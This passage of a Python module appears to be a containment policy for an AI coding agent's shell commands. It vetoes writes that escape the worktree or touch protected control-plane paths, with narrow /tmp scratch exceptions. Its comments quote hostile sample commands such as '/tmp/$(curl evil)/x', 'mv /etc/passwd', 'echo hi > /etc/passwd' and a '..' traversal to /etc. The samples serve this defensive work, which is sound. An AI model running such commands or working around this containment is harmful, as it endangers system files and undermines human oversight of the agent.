#   `lib-dispatch-lib-<nom>-fixtures.sh` directly in `tests/`, anchored at both
#   ends. The `-fixtures` suffix keeps the suite skeleton
#   `lib-dispatch-lib-suite.sh` and the library `lib-mika-bin.sh` out.
# * WRITE: a `bash-redirect` segment admitted under
#   `_CPP328_FIXTURES_RULE_ID`, whose shape is APPEND ONLY: `>>`, never `>`
#   (a library starts with a header written by Write; `>` could clobber one).
# * The pair does not cross the cpp#325 one: the cpp#325 shape with this
#   rule_id, or this shape with the cpp#325 rule_id, stays refused.
#
# SOLE CONSUMER: senara-solutions/mika#3178. REMOVAL CONDITION: remove this
# entry together with the cpp#325 one and the
# `bash-sed-range-extract-3178-fixtures` rule when mika#3178 is closed
# (dormant claude-pilot#326).
_CPP328_FIXTURES_RULE_ID = "bash-sed-range-extract-3178-fixtures"
_CPP328_FIXTURES_TARGET_RE = re.compile(
    r"^skills/bundled/_shared/tests/lib-dispatch-lib-[a-z0-9_-]+-fixtures\.sh$"
)
# Byte-identical to the YAML rule's pattern; a test pins the equality.
_CPP328_FIXTURES_SEGMENT_RE = re.compile(
    r"^sed +-n +'[0-9]+,[0-9]+p' +skills/bundled/_shared/test-dispatch-lib\.sh"
    r" +>> *skills/bundled/_shared/tests/lib-dispatch-lib-[a-z0-9_-]+-fixtures\.sh *$"
)

# The ratified exceptions, as PAIRED entries keyed on the admitting rule_id:
# a rule_id selects its own segment shape and its own path anchor, and no
# other.
_CONTROL_PLANE_EXCEPTIONS: dict[str, tuple[re.Pattern[str], re.Pattern[str]]] = {
    _CPP325_RANGE_EXTRACT_RULE_ID: (
        _CPP325_RANGE_EXTRACT_SEGMENT_RE,
        _CPP325_RANGE_EXTRACT_TARGET_RE,
    ),
    _CPP328_FIXTURES_RULE_ID: (
        _CPP328_FIXTURES_SEGMENT_RE,
        _CPP328_FIXTURES_TARGET_RE,
    ),
}

# The literal path each pattern above protects, one per pattern, for the
# question the patterns cannot answer: whether a DIRECTORY contains control
# plane. A cargo build directory is such a directory — `cargo clean` removes it
# whole — so `--target-dir .` or `--target-dir .github` reaches the control
# plane without matching any pattern (cpp#248). A test pins the pairing.
_CONTROL_PLANE_ROOTS: tuple[str, ...] = (
    ".git",
    ".github/workflows",
    ".claude",
    "skills/bundled",
    "crates/mika-agent/src/well_known_agents.rs",
    ".mika",
)


def _contains_control_plane(rel: str) -> bool:
    """Whether the worktree-relative directory *rel* is, contains, or lies on
    the control plane. ``.`` is the worktree root, which contains all of it."""
    if rel == ".":
        return True
    if any(p.match(rel) for p in _CONTROL_PLANE_PATTERNS):
        return True
    return any(root.startswith(rel + "/") for root in _CONTROL_PLANE_ROOTS)


def _segment_redirect_targets(seg: str) -> list[str] | None:
    """Every file-redirect target in *seg* (cpp#155), quote-masked first.

    Thin wrapper around ``tier1._redirect_targets`` that applies
    ``_mask_quoted_redirect_chars`` (cpp#157) before extraction, for the same
    reason ``_redirect_destination_veto_reason`` does: ``_redirect_targets`` is
    quote-blind, so a ``>`` inside quotes (``echo 'a>b'``) would otherwise
    fabricate a phantom target naming nothing bash ever writes to. Shared by
    both ``_segment_write_kind`` (classification) and
    ``_extract_write_destinations`` (extraction) so the two calls can never
    disagree on what a segment's redirects are.
    """
    return _redirect_targets(_mask_quoted_redirect_chars(seg))


def _segment_write_kind(seg: str) -> str | None:
    """Classify a command segment by the file-write it performs, from its leading
    command word only (rule-order-independent) for ``cp``/``mv``/``mkdir``/
    ``git show >``, or from the presence of a real file-target shell redirect
    (``>``, ``>>``, ``N>``, ``N>>``, ``&>``, ``&>>``) for any other verb —
    ``echo``, ``cat``, ``tee``, and anything else that writes via redirection
    (cpp#155). Returns the write-kind key, or ``None`` for a non-write segment.

    The redirect classification is a FALLBACK, checked only after the four
    leading-word cases: a ``cp``/``mv``/``mkdir``/``git show`` segment that
    happens to ALSO carry a trailing redirect keeps its existing write-kind and
    existing (unchanged) destination extraction — extending that combination is
    out of scope for cpp#155, which targets verbs `_segment_write_kind`
    classifies not at all.

    A segment whose only redirect targets are fd-duplication (``>&M``,
    ``N>&M``) or process substitution (``>(``) is NOT classified: those name no
    file (`_segment_redirect_targets` skips them, same as
    `_redirect_destination_veto_reason`), so a plain `cmd 2>&1 | tail` segment
    stays unclassified, exactly as before this change.

    A redirect whose target cannot be extracted at all (`_segment_redirect_
    targets` returns ``None`` — unbalanced quotes, a trailing bare ``>``) is
    STILL classified: `_extract_write_destinations` then also returns ``None``
    for it, and `_destination_veto_reason`'s existing fail-closed branch
    ("destination could not be parsed") vetoes it — the same fail-closed
    direction every other write-kind already takes on an unparseable operand.
    """
    m = _LEADING_CMD_RE.match(seg)
    if not m:
        return None
    cmd = m.group(1)
    if cmd in ("cp", "mv"):
        return "bash-cp-mv"
    if cmd == "mkdir":
        return "bash-mkdir"
    if cmd == "git" and _GIT_SHOW_RE.match(seg) and ">" in seg:
        return "bash-git-show-redirect"
    targets = _segment_redirect_targets(seg)
    if targets is None or targets:
        return "bash-redirect"
    return None


def _subst_aware_word_split(seg: str) -> list[str] | None:
    """Word-split a segment like the shell, but treat a command substitution
    (``$(…)`` or `` `…` ``) as an OPAQUE LEXICAL UNIT: the whitespace INSIDE a
    substitution never ends a word (cpp#258). Surrounding quotes are removed the
    way ``shlex`` / bash would; the substitution's own bytes are kept verbatim,
    inner whitespace included. Returns ``None`` when a quote or a substitution is
    left unbalanced — the operand is then UNEVALUABLE, and the (lethality-only)
    caller treats that as survivable rather than a proven escape.

    Why this exists: ``shlex.split`` (``_shlex_operands``) splits an UNQUOTED
    ``$(id -u)`` on its internal space, truncating ``mkdir -p
    /tmp/compound-engineering-$(id -u)/x`` to the operand ``/tmp/compound-
    engineering-$(id`` — a token the uid-tolerant scratch whitelist (axis B,
    mika#2562) no longer recognizes, so a PARSE DEFECT was read as a PROVEN
    containment escape and killed the pilot (mika#1833). Respecting the
    substitution hands the whole operand to the EXISTING whitelist instead.

    LINEAR — a single left-to-right pass, no regex and no backtracking — so a
    2000-char operand with deeply nested ``$(`` is O(n) with no ReDoS surface
    (the cpp#250 lesson: a substitution scanner must never be a backtracking
    regex). This is a lethality-path containment *reader*, not a shell parser:
    it does not evaluate anything, it only keeps a substitution's bytes together
    so the whole literal operand reaches the unchanged downstream checks.
    """
    tokens: list[str] = []
    cur: list[str] = []
    has_cur = False  # a word has started (so `""`/`''` yields an empty token)
    depth = 0  # `$( … )` nesting depth
    in_backtick = False
    in_squote = False
    in_dquote = False
    i, n = 0, len(seg)
    while i < n:
        c = seg[i]
        if in_squote:
            # single quotes are fully literal until the closing quote
            cur.append(c)
            if c == "'":
                in_squote = False
            i += 1
            continue
        # A command substitution opens even inside double quotes (bash expands
        # `$(…)` there); its internal whitespace must not split the word.
        if c == "$" and i + 1 < n and seg[i + 1] == "(":
            depth += 1
            cur.append("$(")
            has_cur = True
            i += 2
            continue
        if depth > 0:
            # Verbatim copy inside `$(…)`, tracking only paren nesting so a
            # nested `$(…)` or a literal `(`/`)` closes at the right place.
            if c == "(":
                depth += 1
            elif c == ")":
                depth -= 1
            cur.append(c)
            has_cur = True
            i += 1
            continue
        if c == "`":
            in_backtick = not in_backtick
            cur.append(c)
            has_cur = True
            i += 1
            continue
        if in_backtick:
            cur.append(c)
            has_cur = True
            i += 1
            continue
        if c == "'" and not in_dquote:
            in_squote = True
            has_cur = True
            i += 1
            continue
        if c == '"':
            in_dquote = not in_dquote
            has_cur = True
            i += 1
            continue
        if in_dquote:
            cur.append(c)
            has_cur = True
            i += 1
            continue
        if c.isspace():
            if has_cur:
                tokens.append("".join(cur))
                cur = []
                has_cur = False
            i += 1
            continue
        cur.append(c)
        has_cur = True
        i += 1
    if in_squote or in_dquote or depth > 0 or in_backtick:
        return None  # unbalanced → unevaluable
    if has_cur:
        tokens.append("".join(cur))
    return tokens


def _shlex_operands(seg: str) -> list[str] | None:
    """POSIX shell word-split of a segment (quotes removed the way bash would),
    or ``None`` on a tokenization error (unbalanced quotes) so the caller fails
    closed. Using shlex — not ``str.split`` — is load-bearing: a quoted operand
    with spaces (`cp src "esc/a grep b"`) must yield the real path `esc/a grep b`,
    not the fragments `"esc/a` / `b"`, or the symlink/control-plane component is
    never seen."""
    try:
        return shlex.split(seg)
    except ValueError:
        return None


def _extract_cp_mv_destination(seg: str) -> list[str] | None:
    """Destination operand of a `cp`/`mv` segment (the write target).

    The `bash-cp-mv` YAML rule already rejects any `..`/absolute/`~`/`$` operand,
    so an allowed segment has only relative operands. The destination is the
    `-t`/`--target-directory` value when present, else the last positional
    operand. Returns ``None`` (fail-closed) when no destination is parseable.
    """
    tokens = _shlex_operands(seg)
    if tokens is None or len(tokens) < 3:  # need command + >= 1 source + dest
        return None
    rest = tokens[1:]
    for i, tok in enumerate(rest):
        # `-t DIR` and the GNU combined short-flag forms (`-rt DIR`, `-vt DIR`,
        # …) put the TARGET DIRECTORY in the next token and make every positional
        # a source — so the real write destination is `<DIR>/<src>`, NOT the last
        # positional. Missing this validates a benign source operand while bytes
        # land in an unchecked (possibly escaping or control-plane) directory.
        # A short cluster ending in `t` means `-t` is its last, arg-taking flag.
        if (tok == "--target-directory" or _CP_MV_TARGET_FLAG_RE.fullmatch(tok)) and i + 1 < len(rest):
            return [rest[i + 1]]
        if tok.startswith("--target-directory="):
            return [tok.split("=", 1)[1]]
    non_flags = [t for t in rest if not t.startswith("-")]
    if len(non_flags) < 2:  # need >= 1 source + destination
        return None
    return [non_flags[-1]]


def _extract_cp_mv_sources(seg: str) -> list[str] | None:
    """Source operand(s) of a `cp`/`mv` segment — every positional that is NOT
    the write destination. For the `-t`/`--target-directory` form every
    positional is a source (the target directory is the flag value); otherwise
    the destination is the last positional and the rest are sources. Returns
    ``None`` (fail-closed) when the operands cannot be parsed.

    cpp#280: the `mv` source-containment gate (`_mv_has_escaping_source`) needs
    these because a `mv` SOURCE is a WRITE (it is DELETED from its origin),
    unlike a `cp` source (a read) — so a `mv` out of the worktree/scratch
    envelope must stay lethal even when its destination is carved as scratch.
    """
    tokens = _shlex_operands(seg)
    if tokens is None or len(tokens) < 3:  # need command + >= 1 source + dest
        return None
    rest = tokens[1:]
    for i, tok in enumerate(rest):
        if (
            tok == "--target-directory" or _CP_MV_TARGET_FLAG_RE.fullmatch(tok)
        ) and i + 1 < len(rest):
            # `-t DIR`: DIR (rest[i+1]) is the target; every OTHER positional is
            # a source.
            srcs = [
                t
                for j, t in enumerate(rest)
                if not t.startswith("-") and j != i + 1
            ]
            return srcs or None
        if tok.startswith("--target-directory="):
            srcs = [t for t in rest if not t.startswith("-")]
            return srcs or None
    non_flags = [t for t in rest if not t.startswith("-")]
    if len(non_flags) < 2:  # need >= 1 source + destination
        return None
    return non_flags[:-1]


def _mv_has_escaping_source(command: str, seg: str, cwd: str) -> bool:
    """cpp#280 (gate-KO on cpp#279): whether a `mv` segment has a SOURCE operand
    that escapes BOTH the worktree and every recognized scratch root — in which
    case the derived-/mktemp-scratch DESTINATION carve must NOT fire and the deny
    stays TERMINAL.

    For `mv` the source is a WRITE — it is DELETED from its origin — so
    `mv /etc/passwd "$D/"` MOVES a system file into scratch and must stay lethal.
    `cp`'s source is only a READ (`cp /etc/passwd "$D/"` stays survivable, cpp#279
    AC3), so this returns ``False`` for any non-`mv` segment and the `cp` carve is
    byte-identical to cpp#279. The verb is read from the segment's leading word
    (`_LEADING_CMD_RE`), the SAME classification `_segment_write_kind` uses.

    A source is CONTAINED (non-escaping) when it roots at a recognized scratch —
    the SAME `_is_transitive_ce_scratch_sink_target` (derived `$VAR` scratch) /
    `_is_mktemp_scratch_redirect_target` (same-command `$(mktemp)` var) /
    `_is_sanctioned_tmp_scratch` (literal `/tmp/…`) the DESTINATION axis itself
    recognizes — OR it is a clean worktree-relative operand: not absolute, not
    `$`/`~`-rooted, with no `..` component. A clean relative source always names
    something inside the worktree (and `mv` relocates a symlink ENTRY rather than
    following it), so its deletion is in-envelope — the SAME "contained by
    accident" posture the cpp#209 `$VAR`-destination carve already relies on.

    The classification is purely LEXICAL, deliberately NOT `is_within_project`:
    that fails closed to ``False`` for every path in a torn-down worktree (the
    cpp#209 incident window), which would BOTH mask an out-of-tree source and
    wrongly terminalize a legitimate relative one — so a literal `mv crates/x.rs
    "$D/"` must stay survivable in both cwd worlds (the ratified cpp#209 mv
    positive) while `mv /etc/passwd "$D/"` stays terminal in both. A `mv` whose
    operands cannot be parsed fails closed to escaping (the deny stays terminal).
    """
    m = _LEADING_CMD_RE.match(seg)
    if m is None or m.group(1) != "mv":
        return False
    sources = _extract_cp_mv_sources(seg)
    if sources is None:
        return True  # unparseable operands → fail closed (stays terminal)
    for src in sources:
        if (
            _is_transitive_ce_scratch_sink_target(command, src, cwd)
            or _is_mktemp_scratch_redirect_target(command, src)
            or _is_sanctioned_tmp_scratch(src)
        ):
            continue
        if (
            src.startswith("~")
            or src.startswith("$")
            or Path(src).is_absolute()
            or any(part == ".." for part in src.split("/"))
        ):
            return True
    return False


def _extract_mkdir_destinations(seg: str) -> list[str] | None:
    """Every directory operand of a `mkdir` segment (each is created).

    A space-separated option value (e.g. ``-m 755``) survives as a pseudo-operand,
    which is harmless: it resolves in-worktree and is not control-plane, so it
    never produces a false deny while the real target(s) are still validated.
    """
    tokens = _shlex_operands(seg)
    if tokens is None or len(tokens) < 2:
        return None
    dests = [t for t in tokens[1:] if not t.startswith("-")]
    return dests or None


def _extract_write_destinations(kind: str, seg: str) -> list[str] | None:
    """Destination operand(s) for a write-capable segment, or ``None`` to fail
    closed when the destination cannot be parsed. ``kind`` is the structural
    write-kind from ``_segment_write_kind``, never a policy rule_id."""
    if kind in ("bash-git-show-redirect", "bash-redirect"):
        # cpp#195 follow-up: `bash-git-show-redirect` used to extract only ONE
        # target, via an anchored regex (`>\s*([\w./-]+)\s*$`) matching just
        # the LAST redirect on the line — correct for the single-redirect
        # shape the `bash-git-show-redirect` YAML rule admits, but silently
        # wrong for any OTHER shape reaching this write-kind (classified
        # structurally, not by rule_id — see `_segment_write_kind`), such as
        # the real mika#2471 command's `> /tmp/x 2>/dev/null`: the stdout
        # target was never even looked at, only the trailing `2>/dev/null`
        # was, and that target then had no carve-out either (below). Reusing
        # `_segment_redirect_targets` — the SAME extraction `bash-redirect`
        # already uses, and what `_segment_write_kind` itself calls to
        # classify a segment `bash-redirect` in the first place — walks EVERY
        # redirect on the line, so every target is validated, not just the
        # last one written.
        #
        # `_segment_redirect_targets` distinguishes "found redirects but one
        # target was unparseable" (``None``) from "no redirect at all"
        # (``[]``) -- a distinction that never arises through the real
        # classification path (`_segment_write_kind` only ever assigns
        # `bash-redirect` when at least one target-bearing redirect exists;
        # `bash-git-show-redirect` likewise requires ``">" in seg``), but
        # DOES arise from a directly-constructed, kind/seg-mismatched call
        # (`_extract_write_destinations("bash-git-show-redirect", "git
        # show")` -- no redirect at all). Normalize the empty case to
        # ``None`` too, so this function's OWN fail-closed contract ("``None``
        # when the destination cannot be determined") stays exactly what it
        # was before this refactor, for every caller, not only the one this
        # function's usual caller (`_destination_veto_reason`) happens to
        # treat identically (its `if not dests` already folds both).
        targets = _segment_redirect_targets(seg)
        return targets if targets else None
    if kind == "bash-cp-mv":
        return _extract_cp_mv_destination(seg)
    if kind == "bash-mkdir":
        return _extract_mkdir_destinations(seg)
    return None


def _is_control_plane_path(dest: str, cwd: str) -> bool:
    """Whether ``dest`` (resolved against the worktree ``cwd``) lands on the
    agent's control plane (cpp#42). Operates on the canonical worktree-relative
    path so a symlink resolving INTO the control plane is still caught. Returns
    ``False`` for paths outside the worktree — containment owns that verdict."""
    try:
        resolved_cwd = Path(cwd).resolve(strict=True)
    except OSError:
        return False
    abs_path = (
        Path(dest).resolve(strict=False)
        if Path(dest).is_absolute()
        else (resolved_cwd / dest).resolve(strict=False)
    )
    try:
        rel = abs_path.relative_to(resolved_cwd).as_posix()
    except ValueError:
        return False
    return any(pat.match(rel) for pat in _CONTROL_PLANE_PATTERNS)


def _is_cpp325_control_plane_exception(
    dest: str, cwd: str, *, seg: str, kind: str, rule_id: str | None
) -> bool:
    """Whether ``dest`` falls under one of the ratified exceptions to the
    control-plane denylist (``_CONTROL_PLANE_EXCEPTIONS``: cpp#325 and its
    bounded widening cpp#328). Requires all four: the write is a
    ``bash-redirect``, the policy admitted the command under a rule_id of the
    table, the segment has THAT entry's exact shape, and the RESOLVED
    worktree-relative path matches THAT entry's anchored pattern. Any failure
    to resolve is ``False`` (the control-plane veto then applies)."""
    if kind != "bash-redirect" or rule_id is None:
        return False
    entry = _CONTROL_PLANE_EXCEPTIONS.get(rule_id)
    if entry is None:
        return False
    segment_re, target_re = entry
    if segment_re.match(seg) is None:
        return False
    try:
        resolved_cwd = Path(cwd).resolve(strict=True)
    except OSError:
        return False
    if Path(dest).is_absolute():
        return False
    abs_path = (resolved_cwd / dest).resolve(strict=False)
    try:
        rel = abs_path.relative_to(resolved_cwd).as_posix()
    except ValueError:
        return False
    return target_re.match(rel) is not None


# ── Sanctioned /tmp scratch directory for `mkdir` (cpp#143) ────────────────────
#
# `_destination_veto_reason` (below) is otherwise blind to any distinction
# between "outside the worktree" and "outside the worktree, AND outside every
# other sanctioned location" — it has exactly one sanctioned exception already,
# and this is the second. `_is_sanctioned_pure_heredoc` /
# `bash-cat-heredoc-tmp` (`:322-348` above) already let a pilot write a FILE
# under `/tmp` with no containment veto at all: `cat` is not a write-kind
# `_segment_write_kind` classifies, so a heredoc's `/tmp` destination never
# reaches this function in the first place. `mkdir` IS classified
# (`_segment_write_kind` returns `"bash-mkdir"`), so before this fix the exact
# same boundary — a scratch path under `/tmp`, outside the worktree by
# construction — was vetoed AND terminal for a directory while being routine
# for a file. cpp#143's session `0160cce6` died on `mkdir -p
# /tmp/rt005-empty-nobatch /tmp/rt005-empty-runs/runs`: ordinary test-fixture
# scaffolding for empty/missing-directory cases, exactly the shape a worktree
# (visible to `git status`) is the wrong place to build.
#
# The fix restores the SAME symmetry the heredoc already has, using the SAME
# MECHANISM the heredoc uses — not merely the same target. `_is_sanctioned_
# pure_heredoc` never touches the filesystem: it is a pure LEXICAL check on
# the command string (`_SANCTIONED_HEREDOC_OPENER_RE`, `/tmp/(?!.*\.\.)
# [\w./-]+`) with no `Path.resolve()`, no symlink following. This function
# mirrors that exactly, and that choice is load-bearing, not cosmetic: an
# EARLIER version of this fix resolved the destination via `Path.resolve()`
# (following symlinks, same as `is_within_project`) before checking `/tmp`
# membership — and broke the cpp#38 symlink-escape tests, because a worktree
# symlink crafted to resolve INTO `/tmp` (`esc -> ../../../tmp`, then `mkdir
# esc/x`) would resolve to a `/tmp` path and get exempted, even though the
# pilot never wrote `/tmp` anywhere in the command. Matching on the LITERAL
# operand text closes that: `_extract_mkdir_destinations` already returns the
# raw, un-resolved shlex token, so a symlinked or otherwise indirect route to
# `/tmp` simply does not match this pattern and falls straight through to the
# ordinary containment veto below (cpp#38 unchanged, still catches it).
#
#   * The operand must LITERALLY start with `/tmp/`, contain no `..`
#     anywhere (mirrors the heredoc's own `(?!.*\.\.)`, so `mkdir -p
#     /tmp/../etc/evil` is rejected by the pattern itself — no resolve needed
#     to catch it), and use the same restricted charset (`[\w./-]+`, no
#     shell metacharacters — moot here since the operand already passed
#     `shlex`, but kept identical to the heredoc's for one mental model).
#   * Scoped to `mkdir` ONLY (`_segment_write_kind == "bash-mkdir"`) — `cp`/
#     `mv`/`git show >` into `/tmp` are unaffected and still vetoed exactly as
#     before. Symmetric with the heredoc exception (a `cat`-only carve-out) in
#     spirit, but not merged into it: two structurally different call sites,
#     matched independently, so neither can be widened by editing the other.
_TMP_SCRATCH_MKDIR_RE = re.compile(r"^/tmp/(?!.*\.\.)[\w./-]+$")


def _is_sanctioned_tmp_scratch(
    dest: str, command: str = "", *, for_lethality: bool = False
) -> bool:
    """Whether an (already `mkdir`-classified) raw destination operand is the
    sanctioned ``/tmp`` scratch exception (cpp#143, extended by mika#2562).

    Purely lexical — no filesystem access, no symlink resolution — matching
    ``_is_sanctioned_pure_heredoc``'s own mechanism exactly. ``dest`` must be
    the LITERAL, un-resolved operand (what ``_extract_mkdir_destinations``
    returns): only a command that itself spells ``/tmp/...`` qualifies, so a
    symlink or relative path that merely *resolves into* ``/tmp`` does not —
    it is still caught by the ordinary containment veto below (cpp#38).

    mika#2562 extends this recognition on TWO tightly bounded axes so the
    compound-engineering ce-* scratch preamble
    (``SCRATCH_ROOT="/tmp/compound-engineering-$(id -u)"`` … ``mkdir -p
    "$SCRATCH_ROOT"``) is re-admitted, without reopening the cpp#218 ``$HOME``
    exfil hole. See the block comment above ``tier1._is_uid_tolerant_tmp_scratch``
    for the full boundary and why each axis is safe:

      * AXIS B — a literal ``/tmp`` scratch that carries ONLY a whitelisted uid
        token (``$(id -u)``, `` `id -u` ``, ``$UID``/``${UID}``,
        ``$EUID``/``${EUID}``). Any other substitution/variable still fails.
      * AXIS A — a bare ``$VAR``/``${VAR}`` operand whose value ``command`` itself
        assigns (same command string) to such a uid-tolerant ``/tmp`` scratch
        literal. Requires ``command`` to be passed; a var with no same-command
        ``/tmp``-scratch assignment is NOT recognized and stays under the veto.

    Both axes are refusal-safe by construction: an unrecognized operand simply
    falls through to the cpp#218 (``$``/``~``-rooted) and cpp#38 (containment)
    vetoes exactly as before.

    cpp#268/#266 re-gate (MPC, head `f44b43d` KO): ``for_lethality`` SKIPS axis A
    only (the ``$VAR`` case), deferring it to ``_is_transitive_ce_scratch_mkdir_
    target`` in ``_destination_veto_reason`` — which resolves the var with the
    INVERTED reads-only resolver (``tier1._last_real_assignment_value``) and so
    re-terminalizes a var reassigned OUT of scratch by a form the flat axis-A
    scanner cannot see (``: ${SCRATCH_ROOT:=/etc}``, ``{ SCRATCH_ROOT=/etc; }``,
    ``let``/``IFS= read``, …). The admission/refusal callers keep
    ``for_lethality`` False and the flat axis-A, so admission is byte-identical to
    HEAD; the literal/axis-B exceptions (no var, nothing to reassign) are
    unchanged on both paths.
    """
    if not dest:
        return False
    if _TMP_SCRATCH_MKDIR_RE.match(dest) is not None:
        return True
    # Axis B: literal /tmp scratch tolerating ONLY the whitelisted uid tokens.
    if _is_uid_tolerant_tmp_scratch(dest):
        return True
    # Axis A: a same-command variable assigned to a uid-tolerant /tmp scratch.
    # On the LETHALITY path this is deferred to the inverted transitive carve
    # (see docstring); the flat axis-A would miss a reassignment-out it cannot
    # enumerate.
    if not for_lethality and command and _is_ce_scratch_variable_ref(command, dest):
        return True
    return False


# GNU sed special files (`/dev/stdout`, `/dev/stderr`) and the inert sink
# (cpp#130): a `w` to one of them writes no file on disk.
_SED_W_INERT_DESTINATIONS = frozenset({"/dev/stdout", "/dev/stderr", "/dev/null"})


def _sed_write_veto_reason(
    command: str, cwd: str, *, skip_control_plane: bool = False
) -> str | None:
    """Veto reason for the first sed `w`/`W`/`s///w` destination (cpp#230) that
    is rooted at an unresolved `$`/`~`, resolves outside the worktree, or lands
    on the control plane; else ``None``. Same checks, same order, as the
    cp/mv/mkdir destinations in `_destination_veto_reason`. `/tmp` has no carve:
    a sed write there is outside the worktree, as for `sed -i`.

    ``skip_control_plane`` (cpp#323): drop the control-plane check only, so the
    caller can ask whether anything OTHER than the control plane vetoes.

    Heredoc bodies are blanked first: `_split_compound_command` cuts on a bare
    newline, so a body line quoting ``sed 'w /etc/x' f`` would otherwise read as
    a sed command bash never runs."""
    text = _blank_heredoc_bodies(command) if "<<" in command else command
    for seg in _split_compound_command(text):
        for dest in sed_write_destinations(seg):
            if dest in _SED_W_INERT_DESTINATIONS:
                continue
            if dest.startswith("$") or dest.startswith("~"):
                return (
                    f"sed write destination {dest!r} is rooted at an unresolved "
                    "variable/tilde ($/~) — treated as not contained "
                    "(cpp#230 / cpp#154 D3 anti-respelling)"
                )
            if not is_within_project(dest, cwd):
                return (
                    f"sed write destination {dest!r} resolves outside the "
                    "worktree (cpp#230)"
                )
            if not skip_control_plane and _is_control_plane_path(dest, cwd):
                return (
                    f"sed write destination {dest!r} is on the agent control "
                    "plane (cpp#230 / cpp#42 denylist)"
                )
    return None


def _destination_veto_reason(
    command: str,
    cwd: str,
    *,
    for_lethality: bool = False,
    rule_id: str | None = None,
    skip_control_plane: bool = False,
) -> str | None:
    """Veto reason if any write-capable segment's destination escapes the
    worktree (cpp#38) or lands on the agent control plane (cpp#42); else ``None``.

    ``skip_control_plane`` (cpp#323, default ``False``): drop the control-plane
    check, and only it, so the walk goes on past a control-plane destination
    to the next destination and the next segment. ``None`` then means that no
    destination of the whole command is vetoed for any OTHER reason (escape,
    unresolved root, unparseable operand). Only
    ``_dest_veto_is_contained_control_plane_only`` passes ``True``; every
    refusal caller keeps the default and is unchanged.

    Per-segment so a compound like ``mkdir a && cp s esc/x`` validates each write
    target independently. Each segment is classified STRUCTURALLY by its leading
    command word (``_segment_write_kind``) for ``cp``/``mv``/``mkdir``/
    ``git show >`` — never by a shadowable policy rule_id — or by the presence
    of a real file-target shell redirect for any other verb (cpp#155). Order is
    load-bearing: SANCTIONED-SCRATCH first (cpp#143/#155, `mkdir` or a redirect
    literally under `/tmp` only — see the blocks above and below), then
    CONTAINMENT (the safety boundary), then CONTROL-PLANE (layered policy on an
    already-contained path). Unparseable destinations fail closed (vetoed). The
    caller has already established the whole command as allow + chain-safe, so
    this only decides where the write lands.

    The sanctioned ``cat > /tmp/<token> <<'EOF'`` heredoc (cpp#34/#35, the
    ``bash-cat-heredoc-tmp`` rule) is handled as a WHOLE-COMMAND exemption,
    before the segment split: `_split_compound_command` splits on a bare
    newline (cpp#103), so a naive per-segment walk would read each heredoc BODY
    line as an independent command — a body line that happens to contain
    literal text like ``echo hi > /etc/passwd`` (inert: bash never executes it,
    the quoted delimiter disables expansion) would otherwise be misclassified
    as a live redirect and veto a routine, currently-allowed heredoc write.
    `_is_sanctioned_pure_heredoc` requires the WHOLE first line to be the
    opener (`_SANCTIONED_HEREDOC_OPENER_RE`, itself already pinned to
    `/tmp/(?!.*\\.\\.)[\\w./-]+`) and nothing executable after the terminator, so
    there is no second real command hiding in a command this predicate accepts
    — the shortcut is provably safe, not merely convenient.

    ``for_lethality`` (cpp#201, default ``False``): every existing caller of
    this function wants the REFUSAL question — every disqualified operand is
    vetoed alike, mktemp-rooted or not — and gets it unchanged. The single
    caller that wants the LETHALITY question (``_denial_is_terminal``)
    passes ``True``, which additionally lets a disqualified target that is
    rooted at a variable THIS SAME COMMAND assigned from `mktemp`'s own
    output (``_is_mktemp_scratch_redirect_target``, `tier1.py`) fall through
    as non-veto: that one named idiom is a known-scratch write, so a
    write that is still refused fail-closed (this function's ``False``
    behavior is what actually denies it, via `policy.evaluate`'s
    default-deny reaching this decision at all — this flag never changes
    whether the string is returned to a REFUSAL caller, only whether
    `_denial_is_terminal` treats it as fatal) must not also end the session
    over it. A target disqualified for any OTHER reason — `~`, `..`, a bad
    charset, or a `$`-bearing operand NOT traced to a same-command `mktemp`
    assignment (`$HOME`, `${HOME}`, `$OLDPWD`, `$(whoami)`, a bare `$`) — is
    unaffected by the flag and keeps vetoing under both questions; a blanket
    "any `$`" carve-out was tried and rejected because it regresses the
    ratified `$HOME`-stays-terminal invariant (cpp#154 D3 / cpp#157) — see
    `_is_mktemp_scratch_redirect_target`'s block comment in `tier1.py` for
    the full boundary.
    """
    if not isinstance(command, str) or not command:
        return None
    if _is_sanctioned_pure_heredoc(command):
        return None
    # cpp#230 — LETHALITY ONLY. A sed `w FILE` / `W FILE` / `s///w FILE`
    # destination is a write destination like `sed -i`'s file: proven outside the
    # worktree or on the control plane, the deny is terminal. Gated on
    # ``for_lethality`` so every REFUSAL caller is byte-identical to HEAD: the two
    # admitted sed shapes cannot carry a `w`, and a veto on the allow path would
    # carry `interrupt=True`.
    if for_lethality:
        sed_reason = _sed_write_veto_reason(
            command, cwd, skip_control_plane=skip_control_plane
        )
        if sed_reason is not None:
            return sed_reason
    for seg in _split_compound_command(command):
        kind = _segment_write_kind(seg)
        if kind is None:
            continue
        dests = _extract_write_destinations(kind, seg)
        if not dests:
            return (
                f"write-capable segment ({kind}) destination could not be "
                "parsed — denied fail-closed"
            )
        # cpp#258 — LETHALITY ONLY. `_extract_write_destinations` splits a
        # `mkdir` operand with `shlex`, which breaks an UNQUOTED command
        # substitution (`$(id -u)`, `` `id -u` ``) on its INTERNAL whitespace:
        # `mkdir -p /tmp/compound-engineering-$(id -u)/x` truncates to the
        # operand `/tmp/compound-engineering-$(id`, which the uid-tolerant
        # scratch whitelist (axis B, mika#2562) no longer recognizes — so a
        # PARSE DEFECT was read as a PROVEN containment escape and killed the
        # pilot entering `/ce:code-review` (mika#1833, pilot 39ae2723). Only the
        # LETHALITY question is wrong; the deny is correct and stays. Re-extract
        # the operands respecting substitutions (`_subst_aware_word_split`) and
        # run the WHOLE operands through the SAME downstream checks below:
        #
        #   * The uid-tolerant positive (`$(id -u)`/`` `id -u` `` inside a
        #     `/tmp/…` scratch) now reaches `_is_sanctioned_tmp_scratch` as a
        #     WHOLE token and is recognized → survivable (still refused).
        #   * Every NEGATIVE stays TERMINAL by the unchanged checks on the whole
        #     operand: a non-uid substitution (`/tmp/$(curl evil)/x`), a `..`
        #     traversal, an absolute non-/tmp path (`/etc/x`) all fail the
        #     sanctioned test and veto via `is_within_project`; a `$`/`~`-rooted
        #     operand (`"$HOME/x"`, cpp#218) vetoes before resolution. The uid
        #     whitelist is NOT widened — only the extractor stops truncating.
        #   * An UNBALANCED substitution makes the operand UNEVALUABLE
        #     (`_subst_aware_word_split` returns ``None``); a denial a classifier
        #     cannot parse defaults to survivable, never "proven escape"
        #     (`_denial_is_terminal`'s own doctrine).
        #
        # Gated on ``for_lethality`` AND on a substitution actually being
        # present, so every REFUSAL caller (`for_lethality=False`) and every
        # substitution-free `mkdir` is byte-identical to HEAD: admission is
